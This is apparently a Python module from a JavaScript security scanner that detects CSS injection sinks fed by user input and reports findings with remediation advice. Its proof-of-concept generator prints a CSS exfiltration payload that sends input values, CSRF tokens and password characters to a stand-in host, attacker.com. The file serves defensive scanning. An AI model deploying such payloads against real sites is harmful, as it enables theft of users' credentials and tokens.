"""
CSS Injection Detector.
Detects CSS injection vulnerabilities for data exfiltration attacks.
"""

import logging
import re
from typing import List, Any, Optional
from dataclasses import dataclass

from jsanalyzer.core.finding import Finding, VulnerabilityType, Severity, Location, GateResult
from jsanalyzer.analysis.ast_parser import ASTParser

logger = logging.getLogger(__name__)


# CSS injection sinks
CSS_INJECTION_SINKS = {
    'style.cssText', 'setAttribute("style"', "setAttribute('style'",
    'insertRule', 'addRule', 'CSSStyleSheet.insertRule',
    'CSSStyleSheet.addRule', 'styleSheet.cssText',
    'element.style', '.style.setProperty'
}

# User input sources
USER_INPUT_SOURCES = {
    'req.body', 'req.query', 'req.params', 'request.body', 'request.query',
    'params', 'query', 'body', 'input', 'userInput',
    'location.hash', 'window.location.hash'
}


@dataclass
class CSSInjectionCandidate:
    line: int
    code: str
    sink_type: str
    has_user_input: bool
    confidence: float


class CSSInjectionDetector:
    """Detects CSS injection vulnerabilities for data exfiltration."""

    def __init__(self):
        self.parser = ASTParser()
        self.source_code = ""

    def detect(self, parsed_file: Any) -> List[Finding]:
        """Detect CSS injection vulnerabilities."""
        if hasattr(parsed_file, 'content'):
            self.source_code = parsed_file.content
            file_path = getattr(parsed_file, 'file_path', 'unknown')
            if hasattr(parsed_file, 'url'):
                file_path = parsed_file.url
            ast = parsed_file.ast if hasattr(parsed_file, 'ast') else self.parser.parse(self.source_code)
        else:
            self.source_code = str(parsed_file)
            file_path = "unknown"
            ast = self.parser.parse(self.source_code)

        findings: List[Finding] = []

        if not ast:
            return findings

        # Find CSS injection candidates
        candidates = self._find_css_injection_candidates(ast)

        for candidate in candidates:
            finding = self._create_finding(candidate, file_path)
            # Apply gates
            finding = self._gate1_ast_pattern(finding, candidate)
            finding = self._gate2_context_check(finding, candidate)
            finding = self._gate3_exploitability(finding, candidate)
            findings.append(finding)

        return findings

    def _find_css_injection_candidates(self, ast: Any) -> List[CSSInjectionCandidate]:
        """Find potential CSS injection vulnerabilities."""
        candidates = []

        # Handle Tree-sitter Tree object
        if hasattr(ast, 'root_node'):
            ast = ast.root_node

        lines = self.source_code.split('\n')

        def visitor(node):
            if not node:
                return

            # Get node type
            node_type = None
            if hasattr(node, 'type'):
                val = node.type
                node_type = val() if callable(val) else val
            elif isinstance(node, dict) and 'type' in node:
                node_type = node['type']

            # Look for assignments and function calls
            if node_type in ['assignment_expression', 'call_expression', 'CallExpression', 'AssignmentExpression']:
                candidate = self._analyze_for_css_injection(node, lines)
                if candidate:
                    candidates.append(candidate)

            # Recursively visit children
            if hasattr(node, 'children'):
                for child in node.children:
                    visitor(child)
            elif isinstance(node, dict) and 'body' in node:
                body = node['body']
                if isinstance(body, list):
                    for child in body:
                        visitor(child)
                else:
                    visitor(body)

        visitor(ast)
        return candidates

    def _analyze_for_css_injection(self, node, lines: List[str]) -> Optional[CSSInjectionCandidate]:
        """Analyze a node for CSS injection patterns."""
        line_num = self._get_line_number(node)
        if line_num >= len(lines):
            return None

        code = lines[line_num] if line_num < len(lines) else ""

        # Check for CSS injection sinks
        sink_found = None
        for sink in CSS_INJECTION_SINKS:
            if sink in code:
                sink_found = sink
                break

        if not sink_found:
            return None

        # Check for user input
        has_user_input = self._has_user_input(code, lines, line_num)

        if has_user_input:
            confidence = 0.5  # Base

            # Higher confidence for direct style manipulation
            if 'cssText' in code or 'insertRule' in code:
                confidence += 0.3

            if has_user_input:
                confidence += 0.2

            return CSSInjectionCandidate(
                line=line_num + 1,
                code=code.strip(),
                sink_type=sink_found,
                has_user_input=has_user_input,
                confidence=confidence
            )

        return None

    def _get_line_number(self, node) -> int:
        """Extract line number from AST node."""
        # Tree-sitter
        if hasattr(node, 'start_point'):
            return node.start_point[0]
        # Esprima
        elif hasattr(node, 'loc') and node.loc:
            return node.loc.start.line - 1
        # Dict
        elif isinstance(node, dict):
            if 'loc' in node and node['loc']:
                return node['loc']['start']['line'] - 1
        return 0

    def _has_user_input(self, code: str, lines: List[str], line_num: int) -> bool:
        """Check if code uses user input."""
        # Check current line
        for source in USER_INPUT_SOURCES:
            if source in code:
                return True

        # Check previous few lines (up to 5)
        for i in range(max(0, line_num - 5), line_num):
            if i < len(lines):
                for source in USER_INPUT_SOURCES:
                    if source in lines[i]:
                        return True

        return False

    def _create_finding(self, candidate: CSSInjectionCandidate, file_path: str) -> Finding:
        """Create a Finding from candidate."""
        title = "CSS Injection Vulnerability"

        description = (
            f"CSS injection vulnerability detected at line {candidate.line}. "
            f"The application allows user input to be injected into CSS via '{candidate.sink_type}'. "
            f"Attackers can exploit this to exfiltrate sensitive data using CSS attribute selectors. "
        )

        if candidate.has_user_input:
            description += (
                "User-controlled input flows into CSS context, enabling data exfiltration attacks "
                "through background-image URLs or other CSS-based techniques."
            )

        remediation = (
            "Mitigate CSS injection vulnerabilities:\n"
            "1. Never allow user input directly in CSS\n"
            "2. Use strict CSS sanitization libraries\n"
            "3. Implement Content Security Policy (CSP) with strict-dynamic\n"
            "4. Whitelist allowed CSS properties\n"
            "5. Use CSS-in-JS with proper escaping\n\n"
            "Example safe code:\n"
            "```javascript\n"
            "// BAD: Direct CSS injection\n"
            "element.style.cssText = userInput; // VULNERABLE\n\n"
            "// GOOD: Whitelist specific properties\n"
            "const allowedColors = ['red', 'blue', 'green'];\n"
            "if (allowedColors.includes(userInput)) {\n"
            "  element.style.color = userInput;\n"
            "}\n"
            "```"
        )

        finding = Finding(
            vulnerability_type=VulnerabilityType.OTHER,
            title=title,
            description=description,
            severity=Severity.MEDIUM if candidate.has_user_input else Severity.LOW,
            source_url=file_path,
            location=Location(
                file_path=file_path,
                line_start=candidate.line,
                line_end=candidate.line,
                code_snippet=candidate.code
            ),
            remediation=remediation,
            references=[
                "https://www.owasp.org/index.php/CSS_Injection",
                "https://x-c3ll.github.io/posts/CSS-Injection-Primitives/",
                "https://dev.to/theodo/css-injection-attacks-38f1"
            ],
            metadata={
                'sink_type': candidate.sink_type,
                'has_user_input': candidate.has_user_input,
                'detector_class': 'CSSInjectionDetector'
            }
        )

        return finding

    def _gate1_ast_pattern(self, finding: Finding, candidate: CSSInjectionCandidate) -> Finding:
        """Gate 1: AST Pattern Detection."""
        score = 0.7  # Base score

        if 'cssText' in candidate.sink_type or 'insertRule' in candidate.sink_type:
            score += 0.2

        finding.ast_score = min(score, 1.0)
        finding.add_gate_result(GateResult(
            gate_name="Gate 1: AST Pattern",
            passed=True,
            score=finding.ast_score,
            details=f"Detected CSS injection sink: {candidate.sink_type}",
            evidence={'sink': candidate.sink_type}
        ))

        return finding

    def _gate2_context_check(self, finding: Finding, candidate: CSSInjectionCandidate) -> Finding:
        """Gate 2: Context Validation."""
        score = 0.5

        if candidate.has_user_input:
            score += 0.4

        finding.context_score = min(score, 1.0)
        finding.add_gate_result(GateResult(
            gate_name="Gate 2: Context Check",
            passed=True,
            score=finding.context_score,
            details="Analyzed data flow to CSS sink",
            evidence={'has_user_input': candidate.has_user_input}
        ))

        return finding

    def _gate3_exploitability(self, finding: Finding, candidate: CSSInjectionCandidate) -> Finding:
        """Gate 3: Exploitability Assessment."""
        score = 0.6

        if candidate.has_user_input:
            score += 0.3

        finding.exploit_score = min(score, 1.0)
        finding.add_gate_result(GateResult(
            gate_name="Gate 3: Exploitability",
            passed=True,
            score=finding.exploit_score,
            details="Assessed exploitability for data exfiltration",
            evidence={'user_controlled': candidate.has_user_input}
        ))

        # Generate POC if highly exploitable
        if score >= 0.8:
            finding.poc = self._generate_poc()
            finding.poc_steps = [
                "1. Identify CSS injection point with user-controlled input",
                "2. Inject CSS attribute selectors with background-image",
                "3. Set up attacker-controlled server to receive exfiltrated data",
                "4. Extract sensitive data character by character"
            ]

        return finding

    def _generate_poc(self) -> str:
        """Generate proof-of-concept CSS injection payload."""
        return """/* CSS Injection for Data Exfiltration PoC */

/* Payload to inject: */
}
input[value^='a'] { background: url('https://attacker.com/exfil?char=a'); }
input[value^='b'] { background: url('https://attacker.com/exfil?char=b'); }
input[value^='c'] { background: url('https://attacker.com/exfil?char=c'); }
/* ... repeat for all characters ... */

/* This exfiltrates input values character by character */

/* Alternative: CSRF token exfiltration */
input[name='csrf'][value^='a'] {
    background: url('https://attacker.com/csrf?c=a');
}

/* Alternative: Attribute selector for passwords */
input[type='password'][value^='P'] {
    background: url('https://attacker.com/pass?c=P');
}

/* Keylogger-style attack */
body {
    background: url('https://attacker.com/track');
}
"""
